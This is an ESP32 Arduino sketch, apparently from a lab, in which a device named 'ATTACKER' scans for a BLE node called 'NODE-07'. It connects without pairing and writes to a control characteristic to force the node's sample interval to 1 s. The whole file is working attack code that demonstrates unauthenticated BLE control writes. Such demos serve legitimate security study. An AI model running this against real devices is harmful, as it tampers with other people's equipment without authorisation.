#include <BLEDevice.h>
#include <BLEScan.h>
#include <BLEClient.h>

static BLEUUID SVC_UUID ("a8d17b23-cb47-43fc-b4b1-5e1534bdc5ef");
static BLEUUID CTRL_UUID("c570deea-e78c-4f56-a310-71cfa56656ff");
#define NODE_NAME "NODE-07"

static BLEAddress *foundAddr = nullptr;
static bool        foundAddrIsRandom = false;

class ScanCB : public BLEAdvertisedDeviceCallbacks {
  void onResult(BLEAdvertisedDevice dev) override {
    Serial.printf("ATTACKER: saw device: addr=%s name=\"%s\" rssi=%d\n",
                  dev.getAddress().toString().c_str(),
                  dev.haveName() ? dev.getName().c_str() : "(no name)",
                  dev.getRSSI());
    if (dev.haveName() && dev.getName() == NODE_NAME) {
      Serial.printf("ATTACKER: MATCH found %s at %s\n", NODE_NAME, dev.getAddress().toString().c_str());
      foundAddr = new BLEAddress(dev.getAddress());
      foundAddrIsRandom = (dev.getAddressType() == BLE_ADDR_RANDOM);
      BLEDevice::getScan()->stop();
    }
  }
};

void setup() {
  Serial.begin(115200);
  delay(1000);
  Serial.println("ATTACKER: starting, scanning for NODE-07...");

  BLEDevice::init("ATTACKER");

  BLEScan *scan = BLEDevice::getScan();
  scan->setAdvertisedDeviceCallbacks(new ScanCB());
  scan->setActiveScan(true);
  scan->start(8, false);   // 8 seconds this time, a bit longer

  if (!foundAddr) {
    Serial.println("ATTACKER: never found NODE-07 after full scan window.");
    return;
  }

  BLEClient *client = BLEDevice::createClient();
  bool ok = false;
  for (int attempt = 1; attempt <= 6 && !ok; attempt++) {
    Serial.printf("ATTACKER: connect attempt %d...\n", attempt);
    ok = client->connect(*foundAddr, foundAddrIsRandom ? BLE_ADDR_RANDOM : BLE_ADDR_PUBLIC);
    if (!ok) { Serial.println("ATTACKER: refused - waiting..."); delay(2000); }
  }
  if (!ok) { Serial.println("ATTACKER: connect failed after retries."); return; }
  Serial.println("ATTACKER: connected!");

  BLERemoteService *svc = client->getService(SVC_UUID);
  if (svc == nullptr) { Serial.println("ATTACKER: service not found"); client->disconnect(); return; }

  BLERemoteCharacteristic *ctrl = svc->getCharacteristic(CTRL_UUID);
  if (ctrl == nullptr) { Serial.println("ATTACKER: characteristic not found"); client->disconnect(); return; }

  uint8_t v[2] = {0x01, 0x00};
  ctrl->writeValue(v, 2, true);
  Serial.println("ATTACKER: wrote sample interval = 1 s.");
  client->disconnect();
}

void loop() {}
